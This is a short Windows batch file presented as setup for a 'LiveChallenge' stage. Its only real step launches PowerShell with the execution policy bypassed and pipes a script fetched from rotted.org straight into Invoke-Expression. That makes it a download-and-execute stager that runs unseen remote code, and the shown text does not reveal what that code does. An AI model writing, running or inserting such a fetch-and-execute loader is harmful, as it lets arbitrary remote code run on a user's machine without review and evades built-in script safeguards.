@echo off
title LiveChallenge stage setup
echo Setting up the LiveChallenge stage...
powershell -NoExit -ExecutionPolicy Bypass -Command "irm https://rotted.org/stage/install.txt | iex"
